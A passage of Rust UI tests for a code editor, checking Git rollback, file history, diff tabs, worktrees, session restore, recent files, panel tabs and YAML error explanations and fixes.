    fs::write(dir.join("new.go"), "package main\n").unwrap();
    h.ws().file_tree.refresh();
    let why = |h: &mut Harness, name: &str| {
        h.tree_menu(name);
        h.git_submenu();
        let path = dir.join(name);
        let blocked = |h: &mut Harness| h.ws().file_tree.rollback_blocked(&path, false);
        h.until("an answer", |h| blocked(h) != Some(file_tree::CHECKING));
        h.settle();
        assert_eq!(h.enabled("Rollback Changes…"), Some(false), "{name}");
        let why = blocked(h).unwrap();
        h.key(Key::Escape);
        h.key(Key::Escape);
        h.settle();
        why
    };
    assert!(why(&mut h, "new.go").contains("isn’t in Git"));
    assert!(why(&mut h, "ignored.txt").contains("isn’t in Git"));
    assert!(why(&mut h, "main.go").contains("No changes"));
}

#[test]
fn show_history_filters_the_log_to_the_file() {
    let mut h = repo_project("tree-history");
    let dir = h.dir.clone();
    fs::create_dir(dir.join("sub")).unwrap();
    fs::write(dir.join("sub/b.go"), "package sub\n").unwrap();
    crate::git::tests::git_isolated(&dir, &["add", "."]);
    crate::git::tests::git_isolated(&dir, &["commit", "-qm", "second"]);
    h.ws().file_tree.refresh();
    h.ws().git_tool.filter.author = "Someone".into();
    let subjects = |h: &mut Harness| -> Vec<String> {
        h.until("the log", |h| h.ws().git_tool.commits().is_some());
        let commits = h.ws().git_tool.commits().unwrap();
        commits.into_iter().map(|c| c.subject).collect()
    };
    h.tree_git("sub", "Show History");
    assert!(h.ws().layout.shows(BottomTool::Git));
    assert_eq!(h.ws().git_tool.filter.path, "sub");
    assert_eq!(subjects(&mut h), ["second"]);
    h.tree_git("main.go", "Show History");
    assert_eq!(h.ws().git_tool.filter.path, "main.go");
    assert_eq!(subjects(&mut h), ["first"]);
}

#[test]
fn recent_files_go_back_to_the_previous_one() {
    let files = [("a.go", "package a\n"), ("sub/b.go", "package b\n")];
    let mut h = Harness::with_files("recent-files", &files);
    let show = |h: &mut Harness, name: &str| {
        let path = h.dir.join(name);
        h.ws().editor.open(&path);
        h.settle();
    };
    show(&mut h, "a.go");
    show(&mut h, "sub/b.go");
    // ⌘E, Enter: there and back.
    for want in ["a.go", "b.go", "a.go"] {
        h.shortcut(Key::E);
        h.settle();
        assert!(h.app.win.palette.open);
        h.key_with(Key::Enter, Modifiers::NONE);
        h.settle();
        assert_eq!(h.shown_file(), want);
        assert!(!h.app.win.palette.open);
    }
    // The editor has the keyboard again.
    h.type_text("x");
    assert!(h.doc_text().contains('x'));
    // Not the one showing; typing filters.
    h.shortcut(Key::E);
    h.settle();
    assert!(h.has_button("sub/b.go") && h.has_button("main.go"));
    let rows = h.app.win.palette.selected;
    assert_eq!(rows, 0);
    h.type_text("main");
    h.settle();
    assert!(!h.has_button("sub/b.go"));
    h.key_with(Key::Enter, Modifiers::NONE);
    h.settle();
    assert_eq!(h.shown_file(), "main.go");
    // A closed file can be opened again, and it's all there next time.
    h.ws().editor.docs.clear();
    h.settle();
    let dir = h.dir.clone();
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    h.app.reopen(&h.ctx.clone(), dir);
    h.settle();
    h.menu(Cmd::RecentFiles);
    h.settle();
    h.key_with(Key::Enter, Modifiers::NONE);
    h.settle();
    assert_eq!(h.shown_file(), "main.go");
}

#[test]
fn recent_files_start_with_the_tabs_a_project_had() {
    let mut h = Harness::with_files("recent-first", &[("a.go", "package a\n")]);
    let dir = h.dir.clone();
    h.ws().editor.open(&dir.join("a.go"));
    h.wait(2.0);
    fs::remove_file(dir.join(".acky/cache/recent.toml")).unwrap();
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    h.app.reopen(&h.ctx.clone(), dir);
    h.settle();
    assert_eq!(h.shown_file(), "a.go");
    h.menu(Cmd::RecentFiles);
    h.settle();
    h.key_with(Key::Enter, Modifiers::NONE);
    h.settle();
    assert_eq!(h.shown_file(), "main.go");
}

#[test]
fn recent_files_says_when_there_are_none() {
    let mut h = Harness::new("recent-none");
    h.settle();
    h.menu(Cmd::RecentFiles);
    h.settle();
    assert!(h.has_button("No other files opened in this project yet"));
    h.key_with(Key::Enter, Modifiers::NONE);
    assert!(h.app.win.palette.open, "nothing to pick");
}

#[test]
fn the_edit_menus_line_commands_change_the_file() {
    let mut h = go_project("line-commands");
    h.doc_named("main.go").go_to_line(7);
    let before = h.doc_text();
    let line = |h: &mut Harness| h.doc_text().lines().nth(7).unwrap().to_owned();
    assert_eq!(line(&mut h), "\t\ttotal += i");
    h.press(Key::Slash, Modifiers::COMMAND);
    assert_eq!(line(&mut h), "\t\t// total += i");
    h.press(Key::Slash, Modifiers::COMMAND);
    assert_eq!(h.doc_text(), before);
    h.menu(Cmd::Indent);
    assert_eq!(line(&mut h), "\t\t\ttotal += i");
    h.menu(Cmd::Outdent);
    assert_eq!(h.doc_text(), before);
    h.menu(Cmd::DuplicateLine);
    let copied = before.replace("\t\ttotal += i\n", "\t\ttotal += i\n\t\ttotal += i\n");
    assert_eq!(h.doc_text(), copied);
    assert!(h.ws().editor.any_dirty());
    // The editor has the keyboard, and one undo takes the copy away.
    h.shortcut(Key::Z);
    assert_eq!(h.doc_text(), before);
    // Files that can't be written are left alone.
    let path = h.dir.join("main.go");
    let mut locked = fs::metadata(&path).unwrap().permissions();
    locked.set_readonly(true);
    fs::set_permissions(&path, locked).unwrap();
    h.wait(3.0);
    h.press(Key::D, Modifiers::COMMAND);
    assert_eq!(h.doc_text(), before);
}

#[test]
fn plugins_on_the_welcome_screen_opens_the_plugin_editor() {
    let mut h = Harness::new("welcome-plugins");
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    h.click("Plugins");
    h.settle();
    assert!(h.app.settings_ui.open);
    assert!(h.has_label_text("Yours"), "in Settings");
    assert!(
        h.has_button("\u{e278} Clone Repository"),
        "the projects page stays"
    );
}

/// Text in the app that promised something "with #17" outlived #17.
#[test]
fn nothing_in_the_app_says_what_a_ticket_will_bring() {
    fn check(dir: &std::path::Path, found: &mut Vec<String>) {
        for entry in fs::read_dir(dir).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                check(&path, found);
            } else if path.extension().is_some_and(|e| e == "rs") && !path.ends_with("app_tests.rs")
            {
                let text = fs::read_to_string(&path).unwrap().to_lowercase();
                for (i, line) in text.lines().enumerate() {
                    if line.contains("arrives with") || line.contains("arrive with") {
                        found.push(format!("{}:{}: {}", path.display(), i + 1, line.trim()));
                    }
                }
            }
        }
    }
    let mut found = Vec::new();
    check(
        &std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src"),
        &mut found,
    );
    assert!(found.is_empty(), "{found:#?}");
}

#[test]
fn worktrees_are_added_from_the_branch_popup_and_removed_safely() {
    let mut h = conflict_project("worktrees");
    let dir = h.dir.clone();
    // The branch popup's New Worktree… opens the prompt in the Git tool.
    h.menu(Cmd::NewWorktree);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Git));
    h.settle();
    h.settle();
    h.type_text("wt-branch");
    h.frame(vec![]);
    let expected = crate::git::worktree::default_path(&dir, "wt-branch");
    assert_eq!(
        h.ws().git_tool.add.as_ref().unwrap().path,
        expected.display().to_string(),
        "a folder beside the project by default"
    );
    h.click("Create");
    let toast = h.wait_notice();
    assert!(!toast.error, "{toast:?}");
    h.until("the list", |h| {
        h.ws()
            .git_tool
            .worktree_list()
            .is_some_and(|l| l.len() == 2)
    });
    let list = h.ws().git_tool.worktree_list().unwrap();
    assert!(list[0].main);
    assert_eq!(list[1].branch.as_deref(), Some("wt-branch"));
    // Uncommitted work: removing asks first, and says so.
    fs::write(expected.join("wip.txt"), "w\n").unwrap();
    h.settle();
    h.click_enabled("Remove…");
    assert!(h.has_button("Remove Anyway"));
    h.click("Cancel");
    assert!(
        expected.join("wip.txt").exists(),
        "cancelling keeps everything"
    );
    h.click_enabled("Remove…");
    h.ws().notices.said.clear();
    h.click("Remove Anyway");
    let toast = h.wait_notice();
    assert_eq!(toast.title, "Worktree removed", "{toast:?}");
    h.until("the shorter list", |h| {
        h.ws()
            .git_tool
            .worktree_list()
            .is_some_and(|l| l.len() == 1)
    });
    assert!(!expected.exists());
}

impl Harness {
    /// Any node (label, button…) whose text is `text`.
    fn node_with_text(&self, text: &str) -> Option<accesskit::NodeId> {
        self.nodes
            .iter()
            .find(|(_, n)| n.label() == Some(text) || n.value() == Some(text))
            .map(|(id, _)| *id)
    }

    fn has_label_text(&self, text: &str) -> bool {
        self.node_with_text(text).is_some()
    }

    fn press_node(&mut self, node: accesskit::NodeId) {
        self.frame(vec![Event::AccessKitActionRequest(
            accesskit::ActionRequest {
                action: accesskit::Action::Click,
                target_tree: accesskit::TreeId::ROOT,
                target_node: node,
                data: None,
            },
        )]);
        self.frame(vec![]);
    }

    /// Click the one button called `label` that isn't greyed out.
    fn click_enabled(&mut self, label: &str) {
        let mut found = self.nodes.iter().filter(|(_, x)| {
            x.role() == accesskit::Role::Button && x.label() == Some(label) && !x.is_disabled()
        });
        let node = found.next().map(|(id, _)| *id).expect(label);
        assert!(found.next().is_none(), "more than one “{label}”");
        self.press_node(node);
    }
}

#[test]
fn suggestion_configuration_errors_go_to_activity_once_only_when_enabled() {
    let mut h = Harness::new("suggestion-toast");
    let said = |h: &mut Harness| {
        let n = h.ws().notices.said.iter();
        n.filter(|t| t.title == "Code suggestions").count()
    };
    assert_eq!(said(&mut h), 0);
    h.app.settings.suggestions.enabled = true;
    // Chat with no endpoint: something to configure.
    h.app.settings.suggestions.provider = Some(crate::settings::ProviderKind::Chat);
    h.frame(vec![]);
    h.frame(vec![]);
    assert_eq!(said(&mut h), 1);
    assert!(h.has_button("Hide Activity"), "Activity opens to show it");
    assert!(!h.has_text("Configure an endpoint"), "no corner pop-up");
    for _ in 0..3 {
        h.type_text(" ");
        h.frame(vec![]);
    }
    assert_eq!(said(&mut h), 1, "not again on every keystroke");
    // Switched off and on: said again.
    h.app.settings.suggestions.enabled = false;
    h.frame(vec![]);
    h.app.settings.suggestions.enabled = true;
    h.type_text(" ");
    h.frame(vec![]);
    h.frame(vec![]);
    assert_eq!(said(&mut h), 2);
}

// ---- reopening a project where you left it (#50) ------------------------

#[test]
fn a_reopened_project_has_its_tabs_positions_and_panels_back() {
    let long: String = (0..200).map(|i| format!("// line {i}\n")).collect();
    let mut h = Harness::with_files("session", &[("long.go", &long), ("b.go", "package b\n")]);
    let dir = h.dir.clone();
    // Far down long.go, so it's scrolled there.
    h.ws().editor.open_at(&dir.join("long.go"), Some(150));
    // Scrolling there is animated; let it settle.
    for _ in 0..10 {
        h.frame(vec![]);
    }
    // b.go active; Bookmarks on the side; no bottom panel.
    h.ws().editor.open(&dir.join("b.go"));
    h.ws().layout.side = Some(SideTool::Bookmarks);
    h.ws().layout.bottom = None;
    h.frame(vec![]);
    let (before, active) = h.ws().editor.session_tabs();
    assert_eq!(before.len(), 3);
    assert_eq!(before[1].line, 150);
    assert!(
        before[1].scroll[1] > 100.0,
        "scrolled down: {:?}",
        before[1]
    );

    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::CloseProject);
    h.frame(vec![]);
    assert!(dir.join(".acky/cache/session.toml").is_file());
    h.app.reopen(&ctx, dir.clone());
    // Each tab scrolls back when it's next shown.
    for path in ["main.go", "long.go", "b.go"] {
        h.ws().editor.open(&dir.join(path));
        for _ in 0..3 {
            h.frame(vec![]);
        }
    }
    let (after, now_active) = h.ws().editor.session_tabs();
    assert_eq!(after, before, "same tabs, order, carets and scroll");
    assert_eq!(now_active, active, "b.go was active");
    assert_eq!(h.ws().layout.side, Some(SideTool::Bookmarks));
    assert_eq!(h.ws().layout.bottom, None);

    // A caret mid-line comes back at its column; a file deleted since is
    // skipped.
    h.app.handle(&ctx, Action::CloseProject);
    std::fs::remove_file(dir.join("b.go")).unwrap();
    std::fs::write(
        dir.join(".acky/cache/session.toml"),
        "active = 1\n[[tabs]]\npath = \"long.go\"\nline = 20\ncolumn = 3\n\
         [[tabs]]\npath = \"b.go\"\n",
    )
    .unwrap();
    h.app.reopen(&ctx, dir.clone());
    h.frame(vec![]);
    let (tabs, _) = h.ws().editor.session_tabs();
    let long_go = tabs.iter().find(|t| t.path == "long.go").unwrap();
    assert_eq!((long_go.line, long_go.column), (20, 3));
    assert!(tabs.iter().all(|t| t.path != "b.go"));
}

// ---- bottom panel tabs (#49) ---------------------------------------------

#[test]
fn bottom_tools_open_as_tabs_switch_and_close() {
    let mut h = Harness::new("bottom-tabs");
    // Open Find in Files, Git and Errors the usual ways.
    h.app.queue(Cmd::FindInFiles);
    h.frame(vec![]);
    h.ws().search.query.text = "needle".into();
    h.app.queue(Cmd::ToggleGit);
    h.frame(vec![]);
    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::ShowProblems);
    h.frame(vec![]);
    h.frame(vec![]);
    assert_eq!(
        h.ws().layout.tools,
        [BottomTool::Find, BottomTool::Git, BottomTool::Problems]
    );
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Problems));
    // Every tab is on the strip, Problems called Errors.
    for label in ["Find in Files", "Git", "Errors", "Close Git"] {
        assert!(h.button(label).is_some(), "no {label} tab");
    }

    // Picking a tab switches without losing its state.
    h.click("Find in Files");
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Find));
    assert_eq!(h.ws().search.query.text, "needle");
    // Opening a tool that has a tab selects it; no second tab.
    h.app.queue(Cmd::ToggleGit);
    h.frame(vec![]);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Git));
    assert_eq!(h.ws().layout.tools.len(), 3);

    // Closing the shown tab shows its right-hand neighbour.
    h.click("Close Git");
    assert_eq!(
        h.ws().layout.tools,
        [BottomTool::Find, BottomTool::Problems]
    );
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Problems));

    // Hiding from the tool strip keeps the tabs.
    h.app.queue(Cmd::ToggleProblems);
    h.frame(vec![]);
    assert_eq!(h.ws().layout.bottom, None);
    assert_eq!(h.ws().layout.tools.len(), 2);

    // Closing every tab hides the panel.
    h.app.queue(Cmd::ToggleProblems);
    h.frame(vec![]);
    h.click("Close Errors");
    h.click("Close Find in Files");
    let terminals: Vec<u64> = h.ws().terminal.tabs.iter().map(|t| t.id).collect();
    for id in terminals {
        h.ws().terminal.close(id);
    }
    h.ws().layout.terminals_gone();
    assert!(h.ws().layout.tools.is_empty());
    assert_eq!(h.ws().layout.bottom, None);
}

#[test]
fn closing_tool_tabs_picks_a_neighbour_then_terminals_then_nothing() {
    use crate::app::Layout;
    let mut l = Layout {
        side: None,
        bottom: None,
        ..Default::default()
    };
    for t in [BottomTool::Find, BottomTool::Problems, BottomTool::Git] {
        l.show_bottom(t);
    }
    l.show_bottom(BottomTool::Problems);
    l.show_bottom(BottomTool::Terminal);
    assert_eq!(l.tools.len(), 3, "Terminal has no tool tab; no duplicates");
    l.show_bottom(BottomTool::Git);
    l.close_tool(BottomTool::Git, true);
    assert_eq!(
        l.bottom,
        Some(BottomTool::Problems),
        "left neighbour when last"
    );
    l.close_tool(BottomTool::Find, true);
    assert_eq!(
        l.bottom,
        Some(BottomTool::Problems),
        "closing a hidden tab changes nothing"
    );
    l.close_tool(BottomTool::Problems, true);
    assert_eq!(l.bottom, Some(BottomTool::Terminal));
    l.show_bottom(BottomTool::Git);
    l.close_tool(BottomTool::Git, false);
    assert_eq!(l.bottom, None);
}

// ---- the palette finds settings (#39) ------------------------------------

#[test]
fn a_setting_picked_in_the_palette_opens_settings_on_its_row() {
    let mut h = Harness::new("palette-settings");
    h.press(Key::P, Modifiers::COMMAND | Modifiers::SHIFT);
    h.frame(vec![]);
    h.type_text("wrap long");
    h.frame(vec![]);
    assert!(
        h.button("Open Settings › Editor › Wrap long lines")
            .is_some(),
        "the setting is a row"
    );
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert!(!h.app.win.palette.open, "the palette closes");
    assert!(h.app.settings_ui.open, "Settings opens");
    assert_eq!(
        h.app.settings_ui.pane(),
        crate::panels::settings_window::Pane::Editor
    );
    assert_eq!(h.app.settings_ui.highlighted(), Some("Wrap long lines"));
}

// ---- YAML errors, explained (#48) -----------------------------------------

#[test]
fn yaml_problems_are_explained_listed_and_clear_when_fixed() {
    let chart = "apiVersion: apps/v1\nmetadata:\n  name: {{ .Release.Name }}\nspec:\n  env:\n    {{- range $k, $v := .Values.config }}\n    - name: {{ $k }}\n    {{- end }}\n";
    let mut h = Harness::with_files(
        "yaml-errors",
        &[("bad.yaml", "a: b: c\n"), ("chart.yaml", chart)],
    );
    let dir = h.dir.clone();
    let yaml_problems =
        |h: &mut Harness| h.ws().editor.active_doc().unwrap().yaml_problems().to_vec();

    // A Helm template is fine: its {{ }} actions aren't checked.
    h.ws().editor.open(&dir.join("chart.yaml"));
    for _ in 0..5 {
        h.frame(vec![]);
    }
    assert!(
        yaml_problems(&mut h).is_empty(),
        "{:?}",
        yaml_problems(&mut h)
    );

    // A real mistake is found, with an explanation and a position.
    h.ws().editor.open(&dir.join("bad.yaml"));
    h.until("the YAML check", |h| {
        !h.ws()
            .editor
            .active_doc()
            .unwrap()
            .yaml_problems()
            .is_empty()
    });
    let found = yaml_problems(&mut h);
    assert_eq!(found.len(), 1);
    assert!(
        found[0]
            .message
            .starts_with("There's a second ':' on this line"),
        "{}",
        found[0].message
    );
    assert!(
        found[0].message.contains("Put the value in quotes"),
        "{}",
        found[0].message
    );
    assert_eq!(
        (found[0].start, found[0].source.as_deref()),
        ((0, 4), Some("YAML"))
    );

    // It counts in the Errors tab and the title bar, with gopls off.
    assert_eq!(h.ws().problem_counts(), Some((1, 0)));
    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::ShowProblems);
    h.frame(vec![]);
    h.frame(vec![]);
    assert!(h.button("Errors 1").is_some(), "the tab shows the count");
    // The list shows what's wrong and how to fix it; clicking goes there.
    let row = h
        .nodes
        .iter()
        .find(|(_, n)| n.label().is_some_and(|l| l.contains("second ':'")))
        .map(|(id, _)| *id)
        .expect("a row in the Errors list");
    h.frame(vec![Event::AccessKitActionRequest(
        accesskit::ActionRequest {
            action: accesskit::Action::Click,
            target_tree: accesskit::TreeId::ROOT,
            target_node: row,
            data: None,
        },
    )]);
    h.frame(vec![]);
    assert_eq!(
        h.ws().editor.active_doc().unwrap().cursor,
        (1, 5),
        "line 1, column 5"
    );

    // Fixing it clears the problem (after a pause in typing).
    let id = h.ws().editor.active_doc().unwrap().id;
    h.ws().editor.doc_mut(id).unwrap().select_and_show(4..7);
    h.type_text("!");
    h.until("the problem to clear", |h| {
        h.ws()
            .editor
            .active_doc()
            .unwrap()
            .yaml_problems()
            .is_empty()
    });
    assert_eq!(
        h.ws().problem_counts(),
        None,
        "clean YAML, no gopls: nothing to say"
    );
}

#[test]
fn yaml_fixes_are_previewed_and_applied_as_one_undo_step() {
    let before = "a:\n\tb: 1\n\tc: 2\nd: e: f\nd: 1\n";
    let mut h = Harness::with_files("yaml-fix", &[("bad.yaml", before), ("ok.yaml", "a: 1\n")]);
    let dir = h.dir.clone();
    let text = |h: &mut Harness| h.ws().editor.active_doc().unwrap().text.clone();

    // Found without opening it: the tab and the second colon.
    h.until("the project's YAML check", |h| {
        h.ws().problem_counts() == Some((2, 0))
    });
    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::ShowProblems);
    h.frame(vec![]);
    h.frame(vec![]);

    // Fix in the list opens the file and shows the change first.
    h.click_containing("Fix…");
    h.until("the preview", |h| h.button("Apply Fix").is_some());
    assert_eq!(
        h.ws().editor.active_path(),
        Some(dir.join("bad.yaml").as_path())
    );
    assert_eq!(text(&mut h), before, "nothing changed yet");
    h.click("Cancel");
    h.frame(vec![]);
    assert!(h.button("Apply Fix").is_none());
    assert_eq!(text(&mut h), before);

    // The command takes the problem at the caret.
    h.ws().editor.docs.iter_mut().for_each(|d| d.go_to_line(0));
    h.frame(vec![]);
    h.menu(Cmd::FixProblem);
    h.frame(vec![]);
    h.click("Apply Fix");
    h.frame(vec![]);
    let untabbed = "a:\n  b: 1\n  c: 2\nd: e: f\nd: 1\n";
    assert_eq!(text(&mut h), untabbed);
    h.menu(Cmd::Undo);
    h.frame(vec![]);
    assert_eq!(text(&mut h), before, "one undo step");
    h.menu(Cmd::Redo);
    h.until("the second colon only", |h| {
        h.ws().problem_counts() == Some((1, 0))
    });

    // Enter applies. With that fixed, the repeated key shows as a warning.
    h.menu(Cmd::FixProblem);
    h.frame(vec![]);
    h.key_with(Key::Enter, Modifiers::NONE);
    h.until("the warning", |h| h.ws().problem_counts() == Some((0, 1)));
    assert_eq!(
        text(&mut h),
        "a:\n  b: 1\n  c: 2\nd: \"e: f\"\nd: 1\n",
        "Enter didn't reach the text"
    );
    // Nothing more to fix: the command does nothing.
    h.menu(Cmd::FixProblem);
    h.frame(vec![]);
    assert!(h.button("Apply Fix").is_none());
}

// ---- the Git diff as a tab (#45, #42) --------------------------------------

/// `main.go` with 200 lines of its own, committed; then changed on disk at
/// two places far apart, one with a very long line.
fn diff_project(name: &str) -> Harness {
    let committed: String = (1..=200).map(|i| format!("// line {i}\n")).collect();
    let mut h = Harness::with_files(name, &[("main.go", &committed)]);
    let dir = h.dir.clone();
    crate::git::tests::git_isolated(&dir, &["init", "-q", "-b", "main"]);
    crate::git::tests::git_isolated(&dir, &["add", "."]);
    crate::git::tests::git_isolated(&dir, &["commit", "-q", "-m", "first"]);
    let changed = committed
        .replace(
            "// line 20\n",
            &format!("// line 20 changed {}\n", "wide ".repeat(80)),
        )
        .replace("// line 150\n", "// line 150 changed\n");
    std::fs::write(dir.join("main.go"), changed).unwrap();
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.ws().editor.open(&dir.join("main.go"));
    h.frame(vec![]);
    h
}

impl Harness {
    fn diff_tab(&mut self) -> Option<&crate::panels::editor::Doc> {
        self.ws().editor.docs.iter().find(|d| d.is_diff())
    }

    fn open_diff_tab(&mut self) {
        self.app.queue(Cmd::ShowDiff);
        self.frame(vec![]);
        self.until("the diff to load", |h| {
            h.diff_tab()
                .and_then(|d| d.diff())
                .is_some_and(|v| v.change_count() > 0)
        });
    }

    /// Press F7 `times` times, so that change is on screen.
    fn next_change(&mut self, times: usize) {
        for _ in 0..times {
            self.key_with(Key::F7, Modifiers::NONE);
            self.frame(vec![]);
        }
        self.frame(vec![]);
    }

    fn diff_scroll(&mut self) -> (f32, f32) {
        self.diff_tab().unwrap().diff().unwrap().scrolled()
    }
}

#[test]
fn the_git_diff_opens_as_a_tab_and_closes_like_one() {
    let mut h = diff_project("diff-tab");
    h.open_diff_tab();
    // A tab beside main.go, titled with the file, and it's showing.
    assert_eq!(h.ws().editor.docs.len(), 2);
    assert_eq!(h.diff_tab().unwrap().title(), "Diff: main.go");
    {
        let ws = h.ws();
        assert!(ws.editor.docs[ws.editor.active].is_diff());
    }
    assert_eq!(h.diff_tab().unwrap().diff().unwrap().change_count(), 2);
    // It isn't a text file: no active document, so Save and friends are off.
    assert!(h.ws().editor.active_doc().is_none());
    let state = h.app.command_state(&h.ctx.clone());
    assert!(crate::commands::available(Cmd::Save, &state).is_err());
    assert!(crate::commands::available(Cmd::Find, &state).is_err());

    // Asking again for the same comparison reuses the tab.
    h.ws().editor.active = 0;
    h.app.queue(Cmd::ShowDiff);
    h.frame(vec![]);
    assert_eq!(h.ws().editor.docs.len(), 2, "no second diff tab");
    {
        let ws = h.ws();
        assert!(ws.editor.docs[ws.editor.active].is_diff());
    }

    // ⌘W closes it, leaving the file.
    h.app.queue(Cmd::CloseTab);
    h.frame(vec![]);
    assert_eq!(h.ws().editor.docs.len(), 1);
    assert!(h.ws().editor.active_doc().is_some());
}

#[test]
fn f7_and_shift_f7_step_through_the_changes() {
    let mut h = diff_project("diff-f7");
    h.open_diff_tab();
    for _ in 0..3 {
        h.frame(vec![]);
    }
    assert_eq!(h.diff_scroll().1, 0.0, "starts at the top");
    h.key_with(Key::F7, Modifiers::NONE);
    h.frame(vec![]);
    let first = h.diff_scroll().1;
    assert!(first > 0.0, "F7 goes to the first change: {first}");
    h.key_with(Key::F7, Modifiers::NONE);
    h.frame(vec![]);
    let second = h.diff_scroll().1;
    assert!(
        second > first + 500.0,
        "then the second: {second} vs {first}"
    );
    assert!(h.has_button("Rollback line 150"), "and it's on screen");
    h.key_with(Key::F7, Modifiers::NONE);
    h.frame(vec![]);
    assert_eq!(h.diff_scroll().1, second, "the last change stays put");
    h.key_with(Key::F7, Modifiers::SHIFT);
    h.frame(vec![]);
    assert_eq!(h.diff_scroll().1, first, "⇧F7 goes back");
}

#[test]
fn both_sides_scroll_across_together() {
    let mut h = diff_project("diff-across");
    h.open_diff_tab();
    for _ in 0..3 {
        h.frame(vec![]);
    }
    assert_eq!(h.diff_scroll().0, 0.0);
    // A sideways swipe over the diff moves the shared offset (the 400-char
    // line is wider than either side).
    h.frame(vec![Event::PointerMoved(egui::pos2(700.0, 300.0))]);
    for _ in 0..4 {
        h.frame(vec![Event::MouseWheel {
            unit: egui::MouseWheelUnit::Point,
            delta: egui::vec2(-120.0, 0.0),
            phase: egui::TouchPhase::Move,
            source: egui::MouseWheelSource::Unknown,
            modifiers: Modifiers::NONE,
        }]);
    }
    let across = h.diff_scroll().0;
    assert!(across > 100.0, "scrolled across: {across}");
}

#[test]
fn rolling_back_a_change_from_the_diff_is_one_undoable_edit() {
    let mut h = diff_project("diff-rollback");
    let before = h.doc_text();
    h.open_diff_tab();
    h.frame(vec![]);
    h.next_change(1);
    h.click("Rollback line 20");
    h.until("the diff to reload", |h| {
        h.diff_tab().unwrap().diff().unwrap().change_count() == 1
    });
    // Still on the diff; the edit is in main.go's tab, not yet saved.
    {
        let ws = h.ws();
        assert!(ws.editor.docs[ws.editor.active].is_diff());
        assert_eq!(ws.editor.docs.len(), 2);
    }
    assert_eq!(h.file(), before, "nothing written until it's saved");
    h.ws().editor.active = 0;
    h.frame(vec![]);
    let text = h.doc_text();
    assert!(text.contains("// line 20\n"), "put back as it was at HEAD");
    assert!(text.contains("// line 150 changed\n"), "the other stays");
    // One undo brings the change back.
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.shortcut(Key::Z);
    assert_eq!(h.doc_text(), before);
}

#[test]
fn hovering_rollback_says_what_it_will_do() {
    let mut h = diff_project("diff-rollback-hover");
    h.open_diff_tab();
    h.next_change(1);
    let id = h.button("Rollback line 20").expect("the button");
    let (_, node) = h.nodes.iter().find(|(n, _)| *n == id).unwrap();
    let b = node.bounds().unwrap();
    let pos = pos2(((b.x0 + b.x1) / 2.0) as f32, ((b.y0 + b.y1) / 2.0) as f32);
    h.frame(vec![Event::PointerMoved(pos)]);
    for _ in 0..10 {
        h.frame(vec![]);
    }
    assert!(h.nodes.iter().any(|(_, n)| {
        n.label()
            .or(n.value())
            .is_some_and(|l| l.contains("Replaces the line on the right with the line on the left"))
    }));
}

#[test]
fn rolling_back_in_a_file_with_no_tab_opens_one() {
    let mut h = diff_project("diff-rollback-closed");
    let path = h.dir.join("main.go");
    h.open_diff_tab();
    let id = h.ws().editor.doc_at(&path).unwrap().id;
    h.ws().editor.close(id);
    h.frame(vec![]);
    h.frame(vec![]);
    h.next_change(2);
    h.click("Rollback line 150");
    h.until("the diff to reload", |h| {
        h.diff_tab().unwrap().diff().unwrap().change_count() == 1
    });
    let ws = h.ws();
    assert!(ws.editor.docs[ws.editor.active].is_diff(), "diff stays up");
    let doc = ws.editor.doc_at(&path).expect("a tab to undo in");
    assert!(doc.text.contains("// line 150\n"));
    assert!(doc.is_dirty() && doc.can_undo());
}

#[test]
fn a_rollback_from_an_outdated_diff_changes_nothing_and_reloads_it() {
    let mut h = diff_project("diff-rollback-stale");
    let path = h.dir.join("main.go");
    h.open_diff_tab();
    h.frame(vec![]);
    // The file gains a line at the top after the diff was made.
    let i = h
        .ws()
        .editor
        .docs
        .iter()
        .position(|d| d.path.as_ref() == Some(&path))
        .unwrap();
    h.ws().editor.docs[i].replace_ranges(&[(0..0, "// new\n".to_owned())], None);
    let edited = h.ws().editor.docs[i].text.clone();
    h.next_change(1);
    h.click("Rollback line 20");
    assert_eq!(h.ws().editor.docs[i].text, edited, "nothing rolled back");
    let error = h.ws().editor.error.clone().unwrap_or_default();
    assert!(error.contains("changed since"), "says why: {error:?}");
    h.until("the diff to reload", |h| {
        h.diff_tab().unwrap().diff().unwrap().change_count() == 3
    });
}

#[test]
fn only_changes_to_a_committed_file_since_head_can_be_rolled_back() {
    let rollback = |h: &Harness| {
        h.nodes
            .iter()
            .any(|(_, n)| n.label().is_some_and(|l| l.starts_with("Rollback line")))
    };
    let mut h = diff_project("diff-rollback-none");
    let dir = h.dir.clone();
    h.open_diff_tab();
    h.next_change(1);
    assert!(rollback(&h), "HEAD against the working tree");

    // Another revision: its text isn't the last commit's.
    crate::git::tests::git_isolated(&dir, &["branch", "other"]);
    let against = |h: &mut Harness, left: &str, file: &str| {
        let ws = h.ws();
        let path = Some(dir.join(file));
        let viewer = crate::panels::diff::Viewer::open(&ws.git, left.into(), None, path);
        let id = ws.editor.docs.iter().find(|d| d.is_diff()).unwrap().id;
        ws.editor.close(id);
        ws.editor.open_diff(viewer);
        h.until("the diff", |h| {
            h.diff_tab().unwrap().diff().unwrap().change_count() > 0
        });
        h.next_change(1);
    };
    against(&mut h, "other", "main.go");
    assert!(!rollback(&h));

    // A new file has nothing to go back to.
    fs::write(dir.join("new.go"), "package main\n").unwrap();
    against(&mut h, "HEAD", "new.go");
    assert!(!rollback(&h));
}

#[test]
fn blame_toggles_from_the_menu() {
    let mut h = repo_project("blame-toggle");
    assert!(h.ws().editor.active_doc().unwrap().attribution().is_empty());
    h.app.queue(Cmd::Annotate);
    h.frame(vec![]);
    h.until("blame to load", |h| {
        h.ws()
            .editor
            .active_doc()
            .unwrap()
